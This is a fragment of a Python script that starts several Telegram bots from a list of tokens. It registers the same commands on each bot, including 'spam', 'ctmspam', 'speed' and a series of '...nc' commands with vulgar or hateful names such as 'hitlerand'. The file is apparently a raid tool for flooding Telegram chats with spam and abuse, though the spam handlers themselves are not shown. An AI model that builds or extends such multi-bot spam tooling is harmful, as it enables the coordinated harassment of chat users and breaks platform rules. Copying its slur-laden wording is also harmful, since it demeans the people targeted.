async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(f"𝐅ᴀɪʟᴇᴅ 𝐂ᴏɴᴅᴏᴍs 𝐕𝟷⚜️\n🤖 𝐁ᴏᴛs: {len(bots)}\n𝐔sᴇ /help 𝐓ᴏ 𝐒ᴇᴇ 𝐓ʜᴇ 𝐌ᴇɴᴜ⚜️")

async def main():
    global bots
    print("⚜️𝐒ᴛᴀʀᴛɪɴɢ 𝐅ᴀɪʟᴇᴅ 𝐂ᴏɴᴅᴏᴍs 𝐕𝟷⚜️")
    valid = [t.strip() for t in BOT_TOKENS if t.strip() and len(t.strip()) > 10]
    for token in valid:
        try:
            app = Application.builder().token(token).build()
            info = await app.bot.get_me()
            
            app.add_handler(CommandHandler("start", cmd_start))
            app.add_handler(CommandHandler("help", cmd_help))
            app.add_handler(CommandHandler("wordnc", cmd_wordnc))
            app.add_handler(CommandHandler("kentocod", cmd_kentocod))
            app.add_handler(CommandHandler("chudsuke", cmd_chudsuke))
            app.add_handler(CommandHandler("cudsusu", cmd_cudsusu))
            app.add_handler(CommandHandler("bhavyand", cmd_bhavyand))
            app.add_handler(CommandHandler("cudhina", cmd_cudhina))
            app.add_handler(CommandHandler("arcondom", cmd_arcondom))
            app.add_handler(CommandHandler("cudexx", cmd_cudexx))
            app.add_handler(CommandHandler("hitlerand", cmd_hitlerand))
            app.add_handler(CommandHandler("karandnc", cmd_karandnc))
            app.add_handler(CommandHandler("cudofinc", cmd_cudofinc))
            app.add_handler(CommandHandler("timenc", cmd_timenc))
            app.add_handler(CommandHandler("luntonc", cmd_luntonc))
            app.add_handler(CommandHandler("emonc", cmd_emonc))
            app.add_handler(CommandHandler("spam", cmd_spam))
            app.add_handler(CommandHandler("ctmspam", cmd_ctmspam))
            app.add_handler(CommandHandler("stopspam", cmd_stopspam))
            app.add_handler(CommandHandler("stopnc", cmd_stopnc))
            app.add_handler(CommandHandler("stop", cmd_stop))
            app.add_handler(CommandHandler("stopall", cmd_stopall))
            app.add_handler(CommandHandler("speed", cmd_speed))
            app.add_handler(CommandHandler("addadmin", cmd_addadmin))
            app.add_handler(CommandHandler("deladmin", cmd_deladmin))
            app.add_handler(CommandHandler("admins", cmd_admins))
            app.add_handler(CommandHandler("status", cmd_status))
            
            await app.initialize()
            await app.start()
            if app.updater:
                await app.updater.start_polling()
            
            bots.append({'id': info.id, 'username': info.username, 'bot': app.bot, 'app': app})
            print(f"✅ {info.username} 𝐒ᴛᴀʀᴛᴇᴅ")
        except Exception as e:
            print(f"❌ 𝐅ᴀɪʟᴇᴅ: {e}")
    
    if not bots:
        print("❌ 𝐍ᴏ 𝐁ᴏᴛs 𝐀ᴠᴀɪʟᴀʙʟᴇ")
        return
    
    print(f"\n👑 {len(bots)} 𝐁ᴏᴛs 𝐎ɴʟɪɴᴇ ✅\n")
    await asyncio.Event().wait()

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n𝐓ᴇʀᴍɪɴᴀᴛɪɴɢ...💢")
        controller.stop_all()
        for b in bots:
            try:
                asyncio.create_task(b['app'].stop())
            except:
                pass
        print("𝐓ᴇʀᴍɪɴᴀᴛɪᴏɴ 𝐂ᴏᴍᴘʟᴇᴛᴇ💢")